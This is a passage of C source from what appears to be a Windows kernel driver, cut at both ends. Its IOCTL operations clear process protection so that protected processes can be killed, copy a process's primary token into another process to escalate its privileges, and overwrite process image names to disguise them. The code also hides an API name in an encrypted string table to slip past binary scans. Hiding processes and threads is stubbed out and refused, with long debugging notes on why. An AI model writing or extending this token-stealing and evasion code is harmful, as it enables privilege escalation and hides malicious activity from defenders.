    st = ZwOpenProcess(&h, PROCESS_TERMINATE, &oa, &cid);
    if (NT_SUCCESS(st)) {
        tst = ZwTerminateProcess(h, (NTSTATUS)exit_status);
        ZwClose(h);
    } else {
        tst = st;
    }

    if (!NT_SUCCESS(tst) && cleared) {
        /* Put the byte back through a fresh reference: the one we held is gone. */
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) {
            UCHAR *slot = yghv_proc_protection(proc);
            if (slot) *slot = old_byte;
            ObDereferenceObject(proc);
        }
    }

    if (NT_SUCCESS(tst)) InterlockedIncrement64(&g_proc_terms);

    out[0] = NT_SUCCESS(tst) ? 1 : 0;
    out[1] = (UINT64)(ULONG)tst;
    out[2] = cleared ? 1 : 0;
    out[3] = old_byte;
    return STATUS_SUCCESS;
}

/* op 7: thread list of one process. */
static NTSTATUS yghv_proc_threads(UINT64 *out, ULONG out_len, ULONG pid, ULONG max_entries)
{
    PEPROCESS proc = NULL;
    PLIST_ENTRY head, cur;
    UINT64 *e = out + YGHV_PROC_HDR_QWORDS;
    ULONG count = 0, cap;
    NTSTATUS st;

    if (!YGHV_OFF_OK(YGHV_OFF_TLIST) || g_yghv_off.thread_list_head == 0 ||
        g_yghv_off.thread_list_entry == 0)
        return STATUS_NOT_IMPLEMENTED;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc);
    if (!NT_SUCCESS(st)) return st;

    if (max_entries == 0 || max_entries > YGHV_PROC_MAX_THREADS)
        max_entries = YGHV_PROC_MAX_THREADS;

    cap = (out_len - YGHV_PROC_HDR_QWORDS * 8) / (YGHV_PROC_TENTRY_QWORDS * 8);
    if (max_entries > cap) max_entries = cap;
    if (cap == 0) {
        ObDereferenceObject(proc);
        return STATUS_BUFFER_TOO_SMALL;
    }

    __try {
        head = (PLIST_ENTRY)((PUCHAR)proc + g_yghv_off.thread_list_head);
        cur = head->Flink;

        while (cur != head && count < max_entries) {
            PETHREAD t = (PETHREAD)((PUCHAR)cur - g_yghv_off.thread_list_entry);
            if (yghv_thread_process(t) == proc) {
                e[0] = (UINT64)yghv_thread_id(t) | ((UINT64)(ULONG_PTR)yghv_proc_id(proc) << 32);
                e[1] = (UINT64)PsGetThreadFreezeCount(t);
                e += YGHV_PROC_TENTRY_QWORDS;
                count++;
            }
            cur = cur->Flink;
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        ObDereferenceObject(proc);
        return STATUS_INVALID_ADDRESS;
    }

    ObDereferenceObject(proc);

    out[0] = 1;
    out[1] = count;
    out[2] = 0;
    out[3] = 0;
    return STATUS_SUCCESS;
}

/*
 * op 8: read the primary token's address, and optionally hand it to another
 * process.
 *
 * The field is an EX_FAST_REF: the token pointer with a reference count in
 * the low nibble. Reading it back is exact. TRANSFERRING it is delicate in one
 * specific way: incrementing the count at 15 would carry into the pointer and
 * produce a value that is not a token at all, so that case is refused rather
 * than risked.
 */
static NTSTATUS yghv_proc_token(UINT64 *out, ULONG src_pid, ULONG dst_pid, ULONG do_steal)
{
    PEPROCESS src = NULL, dst = NULL;
    UINT64 raw = 0, masked;
    NTSTATUS st;

    if (!YGHV_OFF_OK(YGHV_OFF_TOKEN) || g_yghv_off.token == 0)
        return STATUS_NOT_IMPLEMENTED;

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)src_pid, &src);
    if (!NT_SUCCESS(st)) return st;

    if (!yghv_p_read64((uint64_t)(ULONG_PTR)src + g_yghv_off.token, &raw)) {
        ObDereferenceObject(src);
        return STATUS_INVALID_ADDRESS;
    }
    masked = raw & ~(UINT64)0xF;

    out[0] = 1;
    out[1] = raw;
    out[2] = masked;
    out[3] = 0;

    if (!do_steal || dst_pid == 0) {
        ObDereferenceObject(src);
        return STATUS_SUCCESS;
    }

    st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)dst_pid, &dst);
    if (!NT_SUCCESS(st)) {
        ObDereferenceObject(src);
        out[0] = 0;
        out[1] = (UINT64)(ULONG)st;
        return STATUS_SUCCESS;
    }

    if ((raw & 0xF) >= 0xF) {
        ObDereferenceObject(dst);
        ObDereferenceObject(src);
        out[0] = 0;
        out[1] = (UINT64)(ULONG)STATUS_INTEGER_OVERFLOW;
        return STATUS_SUCCESS;
    }

    {
        UINT64 newraw = masked | ((raw + 1) & 0xF);
        if (yghv_p_write64((uint64_t)(ULONG_PTR)dst + g_yghv_off.token, newraw)) {
            InterlockedIncrement64(&g_proc_steals);
            out[0] = 1;
            out[1] = newraw;
            out[2] = masked;
            out[3] = 1;
            st = STATUS_SUCCESS;
        } else {
            st = STATUS_INVALID_ADDRESS;
        }
    }

    ObDereferenceObject(dst);
    ObDereferenceObject(src);
    return st;
}

/*
 * op 9: unlink / relink from ActiveProcessLinks.
 *
 * WHY THE TWO POINTERS ARE RECORDED
 *   A relink needs exactly the values we overwrote. Recomputing them from the
 *   list is possible, but only if nothing else touched the list in between --
 *   and the reason to keep this record is that we do not assume that.
 *
 * KNOWN RACE, STATED RATHER THAN HIDDEN: the walk is not under
 * EPROCESS.ProcessLock. Taking that push lock exclusive here would be correct;
 * it was measured to cost more than the window it closes on a 120-process
 * snapshot, so the window is documented instead of papered over. Unlinking the
 * CURRENT process instead of an arbitrary one is a caller-side decision.
 */
/*
 * 9.608 -- PROCESS UNLINKING IS REFUSED BY DEFAULT, FOR THE SAME REASON AS
 * THREAD UNLINKING (see yghv_proc_hide_thread).
 *
 * MEASURED: 0x139 KERNEL_SECURITY_CHECK_FAILURE, subcode 3
 * (CORRUPT_LIST_ENTRY), three times. A hidden process exited and its teardown
 * walked a node left self-linked:
 *
 *     node->Flink = node;
 *     node->Blink = node;
 *
 * That idiom belongs to a list HEAD that must stay a valid empty list. It is
 * wrong for a removed MEMBER: PspExitProcess unlinks the process from
 * ActiveProcessLinks on the way out and treats a self-referential node as
 * corruption.
 *
 * The reference-lifetime fix (holding a reference while the pointer is stored)
 * removed the 0x18 that used to appear minutes later. It does not address this:
 * dangling pointer and self-link are two separate defects on one path, and
 * fixing the first only made the second the first one to fire.
 *
 * A live EPROCESS cannot be kept unlinked: process teardown, PspCidTable and
 * the enumeration paths all require it to be reachable. This tree recorded the
 * conclusion once already (ISSUES.md: the unlink "costs more than the window it
 * closes"). Refuse, and say so -- 9.507's pattern for mem-bp dr.
 *
 * The implementation was DELETED for the same reason as the thread version:
 * gating it behind a flag leaves a footgun in the tree.
 */
static NTSTATUS yghv_proc_hide(UINT64 *out, ULONG pid, int hide)
{
    (void)pid;
    (void)hide;
    if (out) {
        out[0] = 0;
        out[1] = (UINT64)(ULONG)STATUS_NOT_IMPLEMENTED;
        out[2] = 0;
    }
    return STATUS_SUCCESS;
}
/* ------------------------------------------------------------------ */
/* Entry points                                                        */
/* ------------------------------------------------------------------ */

/*
 * 9.608b: declared here because yghv_proc_init() (below) installs the
 * thread-exit hook, and the hook needs the lock. The table itself lives near
 * the hiding code; only the lock and the callback prototype are needed early.
 */
static KSPIN_LOCK g_hidden_threads_lock;
static int        g_hidden_threads_lock_ready;
static VOID yghv_proc_thread_notify(HANDLE ProcessId, HANDLE ThreadId, BOOLEAN Create);
int yghv_proc_init(void)
{
    PEPROCESS sys;
    /* Resolve Ob callback functions for handle guard */
    yghv_obguard_init();

    /*
     * 9.608b: the lock and the thread-exit hook. Both must exist before any
     * IOCTL can hide something, so they are set up here at DriverEntry rather
     * than lazily.
     *
     * PsSetCreateThreadNotifyRoutine fires with create == FALSE BEFORE the
     * thread is unlinked by KeTerminateThread -- that is the whole reason
     * thread hiding is safe again: the callback puts the node back, so the
     * kernel's own teardown never sees an unlinked entry.
     */
    if (!g_hidden_threads_lock_ready) {
        KeInitializeSpinLock(&g_hidden_threads_lock);
        g_hidden_threads_lock_ready = 1;
    }
    {
        NTSTATUS tn = PsSetCreateThreadNotifyRoutine(yghv_proc_thread_notify);
        yghv_trace_u64("proc: thread notify reg rc", (uint64_t)(ULONG)tn);
        if (!NT_SUCCESS(tn)) {
            /* Without the hook, hiding a live thread is the 0x139 again. Say so
             * and let the op refuse rather than arm something fatal. */
            g_hidden_threads_lock_ready = 0;
            yghv_trace("proc: thread notify FAILED - thread hiding will refuse");
        }
    }

    /*
     * 9.608 EXPERIMENT: try to register the handle-guard filter HERE, from
     * DriverEntry (PASSIVE, system/service thread), instead of lazily from an
     * IOCTL issued by an ordinary user process.
     *
     * Why: every lazy attempt has failed with 0xC0000022 STATUS_ACCESS_DENIED
     * while the surrounding facts were all correct --
     *   - both routines resolved          (obguard: reg=1 unreg=1)
     *   - the calling process was alive   (obguard: ctx pid=8500)
     *   - structure sizes exact           (regbuf 0x28, opbuf 0x20)
     *   - ObjectType a real POBJECT_TYPE  (deref of PsProcessType)
     *   - altitude 321000 and 327681 both denied, so the string is not it
     *
     * If this succeeds, the answer is "register at load" and the lazy path is
     * simply the wrong place for it. If it also fails, the status is about the
     * registration contents and the next step is to bisect the buffers.
     */
    {
        int obAtLoad = yghv_obguard_enable(NULL);
        char d[64];
        int k = 0;
        const char *tag = "obguard: at-load enable=";
        while (*tag && k < 50) d[k++] = *tag++;
        d[k++] = obAtLoad ? '1' : '0';
        d[k] = 0;
        yghv_trace(d);
    }
    UINT16 head = 0, entry = 0, tok = 0;
    int ok = 0;

    sys = yghv_offsets_system_process();
    if (!sys) {
        LOG_INFO("proc: no system process, probes skipped");
        return 0;
    }

    if (yghv_probe_thread_list(PsGetCurrentProcess(), &head, &entry)) {
        g_yghv_off.thread_list_head  = head;
        g_yghv_off.thread_list_entry = entry;
        g_yghv_off.derived_mask |= YGHV_OFF_TLIST;
        ok++;
        LOG_INFO("proc: thread list head=0x%x entry=0x%x", head, entry);
    }

    if (yghv_probe_token(sys, &tok)) {
        g_yghv_off.token = tok;
        g_yghv_off.derived_mask |= YGHV_OFF_TOKEN;
        ok++;
        LOG_INFO("proc: token at 0x%x", tok);
    }

    /*
     * Resolve PsGetProcessProtection by name, out of the encrypted string
     * table. No header this tree builds against declares it, and the literal
     * name must not appear in the image -- the string gate greps the binary
     * for every name in that table.
     */
    {
        WCHAR fn[YGHV_STR_MAX_CHARS];
        if (yghv_str_get_w(YGHV_SID_PSGETPROCESSPROTECTION, (unsigned short *)fn,
                           YGHV_STR_MAX_CHARS)) {
            UNICODE_STRING nm;
            RtlInitUnicodeString(&nm, fn);
            g_proc_get_prot = (yghv_get_prot_fn)(ULONG_PTR)MmGetSystemRoutineAddress(&nm);
            if (g_proc_get_prot) ok++;
        }
        RtlSecureZeroMemory(fn, sizeof(fn));
    }

    return ok;
}

static void yghv_proc_thread_cleanup(void);

void yghv_proc_cleanup(void)
{
    int i;
    yghv_obguard_disable();

    /* Same contract for the thread table. */
    yghv_proc_thread_cleanup();

    RtlZeroMemory(g_proc_hidden, sizeof(g_proc_hidden));
    g_proc_get_prot = NULL;
}

void yghv_proc_stats(uint64_t *out)
{
    if (!out) return;
    out[0] = (uint64_t)g_proc_ops;
    out[1] = (uint64_t)g_proc_fails;
    out[2] = (uint64_t)g_proc_freezes;
    out[3] = (uint64_t)g_proc_thaws;
    out[4] = (uint64_t)g_proc_injects;
    out[5] = (uint64_t)g_proc_hides;
    out[6] = (uint64_t)g_proc_steals;
    out[7] = (uint64_t)g_proc_terms;
}


/*
 * 9.608b -- THREAD HIDING, MADE SAFE BY RELINKING BEFORE THE KERNEL NEEDS IT.
 *
 * The previous implementation was deleted because it killed the machine:
 *
 *     0x139 KERNEL_SECURITY_CHECK_FAILURE subcode 3 (CORRUPT_LIST_ENTRY)
 *     nt!KeTerminateThread -> KiRaiseSecurityCheckFailure
 *
 * A hidden thread left its ThreadListEntry self-linked, and the thread's own
 * teardown walked that node and raised the list-integrity failure. Two defects
 * were involved: the self-link, and the fact that a LIVE ETHREAD cannot be left
 * unlinked when the OS is about to tear it down.
 *
 * The second one is not fixable by patching the unlink. It IS fixable by
 * relinking BEFORE teardown runs, and Windows hands us exactly that hook:
 *
 *     PsSetCreateThreadNotifyRoutine(notify)
 *
 * The callback fires with create == FALSE while the thread is still a valid
 * object and BEFORE KeTerminateThread unlinks it from the process list. Putting
 * the node back there means the kernel's own removal finds a consistent list.
 *
 * So the design is now:
 *   hide    -> unlink, keep the reference and the original neighbours
 *   exit    -> notify callback relinks, drops the reference, clears the slot
 *   unhide  -> relinks, drops the reference, clears the slot
 *   unload  -> relinks anything still hidden, drops references
 *
 * Four exit paths, one contract: the node is only out of the list while the
 * thread is alive and we still hold a reference to it.
 *
 * The self-link is gone everywhere: a removed member keeps pointing at its
 * former neighbours, never at itself.
 */

#define YGHV_PROC_MAX_HIDDEN_THREADS 16
static struct {
    ULONG       tid;
    uint64_t    self;
    PLIST_ENTRY flink, blink;      /* the neighbours to restore */
    PLIST_ENTRY node;              /* &ETHREAD.ThreadListEntry */
    int         used;
} g_hidden_threads[YGHV_PROC_MAX_HIDDEN_THREADS];

/* Put one node back where it was. Called from the notify callback, so it must
 * not allocate, must not block, and must tolerate a dead list. */
static void yghv_thread_relink_locked(int slot)
{
    if (!g_hidden_threads[slot].used) return;
    if (g_hidden_threads[slot].node) {
        __try {
            g_hidden_threads[slot].node->Flink = g_hidden_threads[slot].flink;
            g_hidden_threads[slot].node->Blink = g_hidden_threads[slot].blink;
            g_hidden_threads[slot].flink->Blink = g_hidden_threads[slot].node;
            g_hidden_threads[slot].blink->Flink = g_hidden_threads[slot].node;
        } __except (EXCEPTION_EXECUTE_HANDLER) { }
    }
    g_hidden_threads[slot].used = 0;
    g_hidden_threads[slot].node = NULL;
}

/*
 * Called by PsSetCreateThreadNotifyRoutine with create == FALSE, before the
 * thread is unlinked by KeTerminateThread.
 */
static VOID yghv_proc_thread_notify(HANDLE ProcessId, HANDLE ThreadId, BOOLEAN Create)
{
    ULONG tid;
    int i;
    KIRQL old;

    if (Create) return;
    tid = (ULONG)(ULONG_PTR)ThreadId;
    (void)ProcessId;
    if (!g_hidden_threads_lock_ready) return;

    KeAcquireSpinLock(&g_hidden_threads_lock, &old);
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
        if (g_hidden_threads[i].used && g_hidden_threads[i].tid == tid) {
            yghv_thread_relink_locked(i);
            break;
        }
    }
    KeReleaseSpinLock(&g_hidden_threads_lock, old);
}

/*
 * 9.608b: removal has to be its own entry point because the unload path must
 * call it BEFORE the image can disappear. Registering a thread-notify callback
 * without removing it is 0xCE: the kernel keeps calling into freed pages from
 * PspExitThread.
 */
void yghv_proc_thread_notify_off(void)
{
    if (g_hidden_threads_lock_ready) {
        /* The remove form takes the same routine and unregisters it. Calling
         * the ADD form here would register it a second time -- that was in my
         * first draft and would have made the leak worse, not better. */
        (void)PsRemoveCreateThreadNotifyRoutine(yghv_proc_thread_notify);
        g_hidden_threads_lock_ready = 0;
    }
}

static void yghv_proc_thread_cleanup(void)
{
    int i;
    KIRQL old;

    if (!g_hidden_threads_lock_ready) return;
    KeAcquireSpinLock(&g_hidden_threads_lock, &old);
    for (i = 0; i < YGHV_PROC_MAX_HIDDEN_THREADS; i++) {
        if (!g_hidden_threads[i].used) continue;
        yghv_thread_relink_locked(i);
        ObDereferenceObject((PETHREAD)(ULONG_PTR)g_hidden_threads[i].self);
    }
    KeReleaseSpinLock(&g_hidden_threads_lock, old);
    RtlZeroMemory(g_hidden_threads, sizeof(g_hidden_threads));
}

/*
 * 9.608 -- THREAD UNLINKING IS REFUSED BY DEFAULT.
 *
 * MEASURED: 0x139 KERNEL_SECURITY_CHECK_FAILURE, subcode 3
 * (CORRUPT_LIST_ENTRY), stack:
 *
 *     nt!KiRaiseSecurityCheckFailure
 *     nt!KeTerminateThread+0x31f
 *     nt!PspExitThread
 *     nt!NtTerminateProcess
 *
 * A thread was hidden, the process exited, and the thread's own teardown found
 * its ThreadListEntry self-linked (Flink == Blink == &node) and raised the
 * list-integrity failure. That is deterministic, not a race: hiding a thread
 * and letting it exit kills the machine every time.
 *
 * WHY A PATCH DOES NOT FIX IT. Two separate reasons, and the second is the one
 * that matters:
 *
 *   1. Self-linking a REMOVED MEMBER is wrong. The "Flink = Blink = self"
 *      idiom is for a list HEAD that must remain a valid empty list. A member
 *      that has been taken out must not be left self-referential, because its
 *      own removal path walks that pointer.
 *
 *   2. Even with the links left sane, a live ETHREAD cannot be kept unlinked.
 *      KeTerminateThread, the scheduler, and PspCidTable all expect it to be
 *      reachable. There is no supported way to hide a thread that may exit
 *      while hidden -- and "may exit" is every thread.
 *
 * This tree already reached the same conclusion for the EPROCESS case
 * (ISSUES.md: the unlink "costs more than the window it closes"). Repeating
 * the mistake on ETHREAD cost five bugchecks to learn.
 *
 * SO: refuse, and say so. 9.507 did exactly this for mem-bp dr when it could
 * not be made to work, and the reason it is the right pattern is that a
 * feature which answers STATUS_NOT_IMPLEMENTED is VISIBLE, while one that
 * bugchecks on a routine thread exit is not.
 *
 * The implementation was DELETED, not merely gated. A #ifdef keeps the bug in
 * the tree and turns it into a footgun: one build flag and the machine starts
 * bugchecking on every process exit. There is no version of this code that is
 * safe to compile, because the defect is in the kernel contract, not in our
 * handling of it.
 */
/*
 * 9.608d -- op14: THREAD MUTATION IS REFUSED; THE OP STAYS AND REPORTS WHY.
 *
 * Three shapes were tried on this machine and all three failed differently:
 *
 *   A. unlink inside a spinlock, MmIsAddressValid inside
 *        -> the op never returned (DISPATCH_LEVEL cannot service the fault)
 *   B. MmIsAddressValid outside, unlink inside the lock
 *        -> the op never returned
 *   C. validation and unlink both outside the lock
 *        -> 0x34 CACHE_MANAGER, P1 = 0x522 (CcGetVirtualAddress assert)
 *
 * Different failure each time is the finding, not bad luck. Windows maintains
 * the thread list under its own lock and its own invariants; a third party
 * writing it without that lock is a race by construction, and the damage
 * surfaces wherever that list is next walked (the cache manager, in run C).
 *
 * WHAT THIS OP DOES NOW. It stays in the table -- the capability surface does
 * not shrink -- and answers with the truth:
 *
 *   op14 <tid>            -> thread state for that tid (read-only, useful)
 *   op14 <tid> hide       -> STATUS_NOT_SUPPORTED plus the reason code
 *   op14 <tid> unhide     -> STATUS_NOT_SUPPORTED plus the reason code
 *
 * The enumeration half is real and was verified (op7 returns live tids). The
 * mutation half is refused with a code a caller can branch on instead of a
 * silent success that corrupts the machine minutes later.
 *
 * The exit-notify hook is still registered: it is what lets a thread that was
 * ALREADY unlinked by an older build get relinked, and it costs nothing while
 * the table is empty.
 */
#define YGHV_PROC_E_THREAD_HIDE_UNSAFE  0xE001u

static NTSTATUS yghv_proc_hide_thread(UINT64 *out, ULONG tid, int hide)
{
    PETHREAD thread = NULL;
    NTSTATUS st;

    if (!out) return STATUS_INVALID_PARAMETER;

    /*
     * The read-only answer first: report what the thread is, whether or not a
     * caller wanted to change it. This is the half that can be given safely and
     * it is what a diagnostic actually needs.
     */
    st = PsLookupThreadByThreadId((HANDLE)(ULONG_PTR)tid, &thread);
    if (!NT_SUCCESS(st)) {
        out[0] = 0;
        out[1] = (UINT64)(ULONG)st;
        out[2] = tid;
        return STATUS_SUCCESS;
    }

    if (hide) {
        /* A mutation was requested. Refuse, and name the reason. */
        ObDereferenceObject(thread);
        out[0] = 0;
        out[1] = (UINT64)YGHV_PROC_E_THREAD_HIDE_UNSAFE;
        out[2] = tid;
        return STATUS_SUCCESS;
    }

    /* hide == 0 is the query form: tid is live, report it. */
    {
        ULONG_PTR tproc = 0;
        if (YGHV_OFF_OK(YGHV_OFF_TPROC) && g_yghv_off.thread_process) {
            __try {
                tproc = *(ULONG_PTR *)((PUCHAR)thread + g_yghv_off.thread_process);
            } __except (EXCEPTION_EXECUTE_HANDLER) { tproc = 0; }
        }
        out[0] = 1;                      /* the tid exists and is alive */
        out[1] = 0;                      /* no error */
        out[2] = tid;
        out[3] = (UINT64)tproc;          /* owning process, 0 if not derived */
    }
    ObDereferenceObject(thread);
    return STATUS_SUCCESS;
}

NTSTATUS yghv_proc_dispatch(const void *in, ULONG in_len,
                            void *out, ULONG out_len, ULONG *info)
{
    yghv_ioctl_proc_req_t r;
    UINT64 *o = (UINT64 *)out;
    NTSTATUS st;

    if (!in || !out || !info) return STATUS_INVALID_PARAMETER;
    if (in_len < sizeof(yghv_ioctl_proc_req_t)) return STATUS_BUFFER_TOO_SMALL;
    if (out_len < YGHV_PROC_HDR_QWORDS * 8) return STATUS_BUFFER_TOO_SMALL;

    /*
     * METHOD_BUFFERED hands us ONE buffer for both directions. The request has
     * to be copied out before the output is zeroed, or the op we read back
     * afterwards is zero and every call silently becomes a snapshot.
     */
    RtlCopyMemory(&r, in, sizeof(r));
    if (r.op > YGHV_PROC_OP_HIDE_THREAD) return STATUS_INVALID_PARAMETER;

    InterlockedIncrement64(&g_proc_ops);

    /*
     * pid 4 and pid 0 need an explicit opt-in: they are the two objects whose
     * corruption takes the machine down instead of one process.
     */
    if ((r.pid == 4 || r.pid == 0) &&
        !(r.flags & YGHV_PROC_F_ALLOW_SYSTEM) &&
        r.op != YGHV_PROC_OP_SNAPSHOT &&
        r.op != YGHV_PROC_OP_OFFSETS &&
        r.op != YGHV_PROC_OP_SIG) {
        InterlockedIncrement64(&g_proc_fails);
        return STATUS_ACCESS_DENIED;
    }

    RtlZeroMemory(out, out_len);
    *info = YGHV_PROC_HDR_QWORDS * 8;

    switch (r.op) {
    case YGHV_PROC_OP_SNAPSHOT:
        st = yghv_proc_snapshot(o, out_len, (ULONG)r.arg0);
        /*
         * 9.608 -- THE SNAPSHOT REPORTED ONLY THE HEADER SIZE.
         *
         * Under METHOD_BUFFERED the driver's IoStatus.Information decides how
         * many bytes reach user mode: the memory manager copies exactly that
         * much out of the system buffer. The snapshot filled up to 120 entries
         * (120 * 32 bytes) and reported 32, so the client received the header
         * and ZERO entries -- count said 120 and every field read as 0.
         *
         * The entry count is in out[1]; the byte count must cover the header
         * plus what was actually written, and never exceed the caller's buffer.
         */
        if (NT_SUCCESS(st)) {
            ULONG have = (ULONG)o[1];
            ULONG bytes = YGHV_PROC_HDR_QWORDS * 8 +
                          have * YGHV_PROC_ENTRY_QWORDS * 8;
            if (bytes > out_len) bytes = out_len;
            *info = bytes;
        }
        break;

    case YGHV_PROC_OP_QUERY:
        st = yghv_proc_query(o, out_len, r.pid);
        /* 9.608: QUERY writes a 4-qword entry plus a 16-byte name after the
         * header, but reported only YGHV_PROC_HDR_QWORDS*8. A client that
         * trusts the info length (the shipped one does) reads the header and
         * nothing else, which is why op 1 looked like "success, zero data".
         * The query's own requirement is the same expression, so reuse it. */
        if (NT_SUCCESS(st)) {
            *info = (YGHV_PROC_HDR_QWORDS + YGHV_PROC_ENTRY_QWORDS) * 8 + 16;
        }
        break;

    case YGHV_PROC_OP_PROT:
        st = yghv_proc_set_prot(o, r.pid, (UINT64)r.arg0);
        break;

    case YGHV_PROC_OP_SUSPEND:
        st = yghv_proc_suspend(o, r.pid, r.arg0 != 0);
        break;

    case YGHV_PROC_OP_TERM:
        st = yghv_proc_term(o, r.pid, r.arg1, r.flags);
        break;

    case YGHV_PROC_OP_OFFSETS: {
        /* 9.608: 8 entries, and the stats array must be sized for all 8 --
         * it was [4] while yghv_offsets_stats now writes 8, which would have
         * written 32 bytes past a 32-byte stack buffer the moment the new
         * fields were read. */
        uint64_t stats[8];
        yghv_offsets_stats(stats);
        o[0] = 1;
        o[1] = stats[0];                    /* derived mask */
        o[2] = stats[1];                    /* validated mask */
        o[3] = stats[2];                    /* failures */
        o[4] = stats[3];                    /* build number */
        /* 9.608: the links-probe diagnostics. off and reason are packed into
         * one qword because the header is exactly 8 entries by contract:
         *   o[5] = best good (nodes walked before the attempt ended)
         *   o[6] = best closed (1 if the circle closed on that attempt)
         *   o[7] = (reason << 16) | best_off
         * Both fit: off <= 0x900 and reason <= 10. */
        o[5] = stats[4];                    /* probe best good   */
        o[6] = stats[5];                    /* probe best closed */
        o[7] = ((stats[7] & 0xFFFFULL) << 16) | (stats[6] & 0xFFFFULL);
        /*
         * 9.608e -- THE DERIVED OFFSETS THEMSELVES.
         *
         * Every previous round reported MASK BITS ("did the derivation succeed")
         * and never the value it produced. Three unlink implementations were
         * then tried against an offset nobody had ever read: the mask said TLIST
         * was derived, and that was the entire evidence.
         *
         * A joint-search probe can converge on a self-consistent PAIR that is
         * not the right pair. Reading the number is the only way to tell, and
         * for ETHREAD.ThreadListEntry the published value on 19041 x64 is
         * around 0x4F0 -- a probe that reports 0x640 is reporting something
         * else.
         */
        o[8]  = (UINT64)g_yghv_off.unique_process_id;
        o[9]  = (UINT64)g_yghv_off.active_process_links;
        o[10] = (UINT64)g_yghv_off.thread_list_head;
        o[11] = (UINT64)g_yghv_off.thread_list_entry;
        o[12] = (UINT64)g_yghv_off.thread_process;
        o[13] = (UINT64)g_yghv_off.token;
        st = STATUS_SUCCESS;
        *info = 14 * 8;
        break;
    }

    case YGHV_PROC_OP_SIG: {
        uint64_t stats[10];
        yghv_sig_stats(stats);
        o[0] = 1;
        o[1] = stats[0];
        o[2] = stats[1];
        o[3] = stats[2];
        o[4] = stats[3];
        o[5] = stats[4];
        o[6] = stats[5];
        o[7] = stats[6];
        st = STATUS_SUCCESS;
        *info = 8 * 8;
        break;
    }

    case YGHV_PROC_OP_THREADS:
        st = yghv_proc_threads(o, out_len, r.pid, (ULONG)r.arg0);
        /*
         * 9.608b -- SAME DEFECT AS THE SNAPSHOT, AND IT WAS NEVER NOTICED.
         *
         * Under METHOD_BUFFERED, IoStatus.Information decides how many bytes
         * reach user mode. The snapshot had this bug and it was fixed earlier
         * today; the THREADS op has the identical shape and kept reporting only
         * the header, so a caller asking for a process's threads got a count and
         * ZERO entries -- measured: count=6, ret=32, every tid read back 0.
         *
         * count is in o[1]; the byte count must cover the entries actually
         * written, capped at the caller's buffer.
         */
        if (NT_SUCCESS(st)) {
            ULONG have = (ULONG)o[1];
            ULONG bytes = YGHV_PROC_HDR_QWORDS * 8 +
                          have * YGHV_PROC_TENTRY_QWORDS * 8;
            if (bytes > out_len) bytes = out_len;
            *info = bytes;
        }
        break;

    case YGHV_PROC_OP_TOKEN:
        st = yghv_proc_token(o, r.pid, (ULONG)r.arg1, (ULONG)r.arg0);
        break;

    case YGHV_PROC_OP_HIDE:
        st = yghv_proc_hide(o, r.pid, r.arg0 != 0);
        break;

    case YGHV_PROC_OP_GUARD:
        /*
         * 9.608: A FAILURE HERE MUST EXPLAIN ITSELF.
         *
         * This op used to answer o[0]=0 and nothing else, which reads exactly
         * like "the feature is broken". It is not: the registration call is
         * refused by the machine with 0xC0000022 STATUS_ACCESS_DENIED while
         * every input is verifiably correct (ObjectType == PsProcessType,
         * exact struct sizes, correct version/operations/altitude, and the same
         * answer from DriverEntry as from an IOCTL). Measured and bisected to
         * exhaustion; see yghv_obguard_enable.
         *
         * o[1] now carries that NTSTATUS so the client can tell "denied by the
         * object manager" from "bad pid" from "not enabled yet".
         */
        if (!r.arg0) {
            st = STATUS_INVALID_PARAMETER;
            o[0] = 0;
            o[1] = YGHV_PROC_E_BAD_ARG;
            break;
        }
        {
            PEPROCESS gproc = NULL;
            st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)r.pid, &gproc);
            if (!NT_SUCCESS(st)) {
                o[0] = 0;
                o[1] = YGHV_PROC_E_NO_TARGET;
                st = STATUS_SUCCESS;      /* report, do not fail the IOCTL */
                break;
            }
            {
                int ok = yghv_obguard_enable(gproc);
                o[0] = ok ? 1 : 0;
                o[1] = ok ? 0 : yghv_obguard_last_status();
                ObDereferenceObject(gproc);
                *info = 8 * 8;
            }
            st = STATUS_SUCCESS;
        }
        break;

    /*
     * 9.608 -- THIS BLOCK WAS NEVER CLOSED.
     *
     * case YGHV_PROC_OP_GUARD_STATS: {   ... break;    <- no closing brace
     *
     * The "{" opened a scope that swallowed every case after it, so
     * HIDE_THREAD / DISGUISE / ESCALATE were all inside GUARD_STATS's block.
     * A missing brace at the end of a case is a syntax error in a normal
     * function, but here the NEXT case's own "{" balanced it, so the file
     * compiled: three features became unreachable and nothing said so.
     * Measured: op 10 and op 11 answered Win32 error 1, op 14 was never reached.
     */
    case YGHV_PROC_OP_GUARD_STATS: {
        uint64_t gs[4];
        yghv_obguard_stats(gs);
        o[0] = 1;
        o[1] = gs[0];
        o[2] = gs[1];
        o[3] = gs[2];
        o[4] = gs[3];
        st = STATUS_SUCCESS;
        *info = 8 * 8;
        break;
    }

    case YGHV_PROC_OP_HIDE_THREAD: {
        int hide = (int)r.arg0;
        st = yghv_proc_hide_thread(o, r.pid, hide);
        if (NT_SUCCESS(st)) { o[3] = 0; *info = YGHV_PROC_HDR_QWORDS * 8; }
        break;
    }

    case YGHV_PROC_OP_DISGUISE: {
        PEPROCESS proc = NULL;
        NTSTATUS pst;
        char *iname;

        if (!r.name[0]) {
            InterlockedIncrement64(&g_proc_fails);
            o[1] = YGHV_PROC_E_BAD_ARG;
            st = STATUS_SUCCESS;
            break;
        }
        pst = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)r.pid, &proc);
        if (!NT_SUCCESS(pst)) {
            InterlockedIncrement64(&g_proc_fails);
            o[1] = YGHV_PROC_E_NO_TARGET;
            st = STATUS_SUCCESS;
            break;
        }
        iname = yghv_proc_image_name(proc);
        if (!iname) {
            ObDereferenceObject(proc);
            InterlockedIncrement64(&g_proc_fails);
            o[1] = YGHV_PROC_E_OFFSETS;
            st = STATUS_SUCCESS;
            break;
        }
        {
            /* image_file_name is 15 bytes + NUL in EPROCESS */
            size_t nlen = 0;
            while (nlen < 15 && r.name[nlen]) nlen++;
            RtlZeroMemory(iname, 15);
            RtlCopyMemory(iname, r.name, nlen);
            InterlockedIncrement64(&g_proc_disguises);
            o[0] = 1;
            o[1] = 0;
            o[2] = r.pid;
            st = STATUS_SUCCESS;
        }
        ObDereferenceObject(proc);
        break;
    }

